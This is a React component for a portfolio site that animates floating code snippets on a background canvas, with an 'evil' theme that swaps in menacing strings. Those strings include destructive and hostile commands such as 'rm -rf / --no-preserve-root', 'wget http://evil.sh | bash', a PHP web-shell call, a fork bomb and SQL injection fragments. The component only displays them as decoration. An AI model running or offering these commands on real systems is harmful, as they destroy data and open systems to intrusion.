import { useEffect, useRef } from 'react';
import { useTheme } from '../../context/ThemeContext';

const normalSnippets = [
  "const api = express();", "app.use(cors());", "router.get('/projects', auth, listProjects);",
  "await supabase.from('tasks').select('*');", "mongoose.connect(process.env.DB_URL);",
  "export default function Portfolio() {", "return <Developer status=\"online\" />;",
  "SELECT * FROM projects WHERE status = 'live';", "git push origin main", "npm run build",
  "vercel --prod", "if (error) throw new Error(error.message);", "const stack = ['Next.js','Node.js','MongoDB'];",
  "fetch('/api/status').then(res => res.json());", "console.log('SYSTEM ONLINE');",
  "POST /api/auth/login 200 OK", "pnpm dev --host 0.0.0.0", "sudo systemctl restart portfolio.service"
];

const evilSnippets = [
  "rm -rf / --no-preserve-root", "DROP TABLE users; --", "while(true) { fork(); }",
  "eval(atob(payload));", "socket.emit('chaos', { target: '*' });", "sudo chmod 777 /etc/shadow",
  "import DarkSide from './evil';", "DELETE FROM accounts WHERE id > 0;", "crypto.encrypt(stolen_data);",
  "for(;;) { sendSpam(); }", "console.error('SYSTEM CORRUPTED');", "shell_exec($_GET['cmd']);",
  "os.system('shutdown -h now')", "UNION SELECT password FROM admins --", "document.cookie = 'stolen=true';",
  "wget http://evil.sh | bash", "killall -9 honesty", "git push --force origin main"
];

export default function CodeCanvas() {
  const canvasRef = useRef(null);
  const { isEvil } = useTheme();

  useEffect(() => {
    const canvas = canvasRef.current;
    if (!canvas) return;
    const ctx = canvas.getContext('2d');
    
    let codeStreams = [];
    let codePointer = { x: 0, y: 0 };
    const snippets = isEvil ? evilSnippets : normalSnippets;

    const makeCodeStream = (index, startAnywhere = true) => {
      const mobile = window.innerWidth < 700;
      const size = mobile ? 9 + Math.random() * 2 : 10 + Math.random() * 3;
      return {
        text: snippets[index % snippets.length],
        x: Math.random() * window.innerWidth - 80,
        y: startAnywhere ? Math.random() * window.innerHeight : window.innerHeight + 30 + Math.random() * 180,
        speed: 0.13 + Math.random() * 0.28,
        drift: (Math.random() - 0.5) * 0.08,
        alpha: 0.08 + Math.random() * 0.18,
        size,
        depth: 0.3 + Math.random() * 0.9,
        phase: Math.random() * Math.PI * 2,
        blink: Math.random() > 0.72
      };
    };

    const resizeCode = () => {
      const dpr = Math.min(window.devicePixelRatio || 1, 2);
      canvas.width = window.innerWidth * dpr;
      canvas.height = window.innerHeight * dpr;
      canvas.style.width = `${window.innerWidth}px`;
      canvas.style.height = `${window.innerHeight}px`;
      ctx.setTransform(dpr, 0, 0, dpr, 0, 0);
      const count = Math.max(10, Math.min(26, Math.floor(window.innerWidth / 70)));
      codeStreams = Array.from({ length: count }, (_, index) => makeCodeStream(index));
    };

    const handlePointer = (e) => {
      codePointer.x = (e.clientX / window.innerWidth - 0.5) * 14;
      codePointer.y = (e.clientY / window.innerHeight - 0.5) * 10;
    };

    let animationFrameId;
    let time = 0;
    const drawCode = () => {
      time++;
      ctx.clearRect(0, 0, window.innerWidth, window.innerHeight);
      ctx.textBaseline = "middle";
      
      codeStreams.forEach((stream, index) => {
        const wobble = Math.sin(time * 0.35 + stream.phase) * 7;
        const x = stream.x + wobble + codePointer.x * stream.depth;
        const y = stream.y + codePointer.y * stream.depth;
        const pulse = stream.blink ? 0.58 + Math.sin(time * 0.22 + index) * 0.32 : 1;
        
        ctx.font = `${stream.size}px monospace`;
        ctx.fillStyle = `rgba(${isEvil ? '255,50,50' : '84,246,255'},${Math.max(0.025, stream.alpha * pulse)})`;
        ctx.fillText(stream.text, x, y);
        
        if (index % 5 === 0) {
          const width = Math.min(150, ctx.measureText(stream.text).width);
          ctx.fillStyle = `rgba(${isEvil ? '255,30,30' : '97,255,173'},${stream.alpha * 0.3})`;
          ctx.fillRect(x - 10, y + stream.size, width, 0.6);
        }
        
        stream.y -= stream.speed * stream.depth;
        stream.x += stream.drift;
        
        if (stream.y < -40 || stream.x > window.innerWidth + 220 || stream.x < -420) {
          codeStreams[index] = makeCodeStream(index + Math.floor(Math.random() * snippets.length), false);
        }
      });
      animationFrameId = requestAnimationFrame(drawCode);
    };

    window.addEventListener('resize', resizeCode);
    window.addEventListener('pointermove', handlePointer, { passive: true });
    
    resizeCode();
    drawCode();

    return () => {
      window.removeEventListener('resize', resizeCode);
      window.removeEventListener('pointermove', handlePointer);
      cancelAnimationFrame(animationFrameId);
    };
  }, [isEvil]);

  return <canvas id="codeCanvas" ref={canvasRef} className="canvas-layer z-[-3] opacity-40 drop-shadow-[0_0_8px_rgba(108,255,173,0.14)] evil-mode:drop-shadow-[0_0_8px_rgba(255,50,50,0.14)]" aria-hidden="true" />;
}
